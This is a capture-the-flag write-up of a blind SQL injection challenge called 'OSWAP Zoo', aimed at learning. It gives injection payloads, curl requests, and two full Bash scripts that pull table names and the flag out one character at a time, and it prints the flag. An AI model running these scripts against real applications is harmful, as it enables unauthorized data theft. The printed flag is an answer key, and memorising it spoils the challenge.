# OWASP Level 0x18 – OSWAP Zoo

**Category:** Web
**Vulnerability:** Boolean-Based Blind SQL Injection
**CWE:** CWE-89
**Difficulty:** Beginner

## 1. Understanding the Challenge

The page displayed:

> How will blind people see my zoo?

It accepted an animal name through the POST parameter `animal` and returned one of two responses:

- `Yes, we have it in my sanctuary`
- `Nope, don't have the money for it`

These responses acted as a Boolean oracle. We could use them to determine whether an injected SQL condition was true or false.

## 2. Confirming SQL Injection

I first tried:

```text
Human' OR '1'='1
```

The application returned:

```text
Yes, we have it in my sanctuary
```

This confirmed that the input was vulnerable to SQL injection.

## 3. Finding the Database and Tables

We identified the database as `zoo`.

To find its tables, we queried `information_schema.tables`.

First, we checked whether the database contained tables:

```bash
curl -s -X POST "http://51.20.129.205:5024/" \
  --data-urlencode "animal=Human' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='zoo')>0-- -"
```

The response was YES.

Then we checked whether the number of tables was exactly two:

```bash
curl -s -X POST "http://51.20.129.205:5024/" \
  --data-urlencode "animal=Human' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='zoo')=2-- -"
```

This also returned YES, confirming that there were two tables.

### Extracting table names

Instead of retrieving the names directly, we checked their characters using `ASCII()` and `SUBSTRING()`.

First, we checked the first character of the first table:

```sql
ASCII(SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema='zoo' ORDER BY table_name LIMIT 1),1,1))=97
```

It returned YES. ASCII 97 represents `a`.

Next, we checked the first character of the second table:

```sql
ASCII(SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema='zoo' ORDER BY table_name LIMIT 1 OFFSET 1),1,1))=99
```

It also returned YES. ASCII 99 represents `c`. (I got this after testing characters from a to n and then from n to z - by binary search )

We used `OFFSET 1` because the tables were ordered alphabetically. The first table started with `a`, while the second started with `c`.

We continued this character-by-character approach to identify the table `confidential`.

### Table enumeration script

The following is a reconstructed version of the Bash script for automating this process:

```bash
#!/bin/bash

url="http://51.20.129.205:5024/"

oracle() {
    response=$(curl -s -X POST "$url" \
        --data-urlencode "animal=Human' AND ($1)-- -")
    [[ "$response" == *"Yes, we have it in my sanctuary"* ]]
}

# Find number of tables
low=0
high=20

while ((low < high)); do
    mid=$(((low + high) / 2))
    if oracle "(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='zoo')>$mid"; then
        low=$((mid + 1))
    else
        high=$mid
    fi
done

count=$low
echo "Number of tables: $count"

# Extract table names
for ((n=0; n<count; n++)); do
    base="SELECT table_name FROM information_schema.tables WHERE table_schema='zoo' ORDER BY table_name LIMIT 1 OFFSET $n"

    low=1
    high=100
    while ((low < high)); do
        mid=$(((low + high) / 2))
        oracle "LENGTH(($base))>$mid" && low=$((mid + 1)) || high=$mid
    done

    name=""
    for ((i=1; i<=low; i++)); do
        lowchar=0
        highchar=127

        while ((lowchar < highchar)); do
            mid=$(((lowchar + highchar) / 2))
            oracle "ASCII(SUBSTRING(($base),$i,1))>$mid" && lowchar=$((mid + 1)) || highchar=$mid
        done

        printf -v char "\\$(printf '%03o' "$lowchar")"
        name+="$char"
    done

    echo "Table: $name"
done
```

The script uses binary search to find the number of tables, the length of each table name, and then each character of the name.

We identified `confidential` as the relevant table and `flag` as its column.

## 4. Checking the Confidential Table

We checked whether the table contained records:

```bash
curl -s -X POST "http://51.20.129.205:5024/" \
  --data-urlencode "animal=Human' AND (SELECT COUNT(*) FROM confidential)>0-- -"
```

The application returned:

```text
Yes, we have it in my sanctuary
```

This confirmed that the table contained data.

## 5. Extracting the Flag

We used another Bash script to retrieve the flag character by character.

First, it found the flag length using binary search. Then it extracted each character using `ASCII()` and `SUBSTRING()`.

```bash
#!/bin/bash

url="http://51.20.129.205:5024/"

oracle() {
    response=$(curl -s -X POST "$url" \
        --data-urlencode "animal=$1")

    [[ "$response" == *"Yes, we have it in my sanctuary"* ]]
}

# Find flag length
query="LENGTH((SELECT flag FROM confidential LIMIT 1))"

low=1
high=100

while [ "$low" -lt "$high" ]; do
    mid=$(( (low + high) / 2 ))

    if oracle "Human' AND ($query)>$mid-- -"; then
        low=$((mid + 1))
    else
        high=$mid
    fi
done

length=$low
echo "Flag length: $length"

# Extract characters
flag=""

for ((i=1; i<=length; i++)); do
    low=0
    high=127

    while [ "$low" -lt "$high" ]; do
        mid=$(( (low + high) / 2 ))
        query="ASCII(SUBSTRING((SELECT flag FROM confidential LIMIT 1),$i,1))"

        if oracle "Human' AND ($query)>$mid-- -"; then
            low=$((mid + 1))
        else
            high=$mid
        fi
    done

    flag+=$(printf "\\$(printf '%03o' "$low")")
    echo -ne "\rExtracting: $flag"
done

echo
echo "Flag: $flag"
```

The script used repeated TRUE/FALSE comparisons to narrow down the ASCII value of each character.

## 6. Retrieved Flag

```text
oswap{dc75b2a15c659eddf195a1dd359725f9}
```

## 7. Vulnerability Explanation

The application directly incorporated user input into an SQL query without properly separating data from SQL commands.

This allowed us to inject conditions and infer database information from the application's responses. Even though the query results were not displayed directly, we could retrieve them through repeated Boolean checks.

**Prevention:** Use prepared statements and parameterized queries instead of directly concatenating user input into SQL queries.
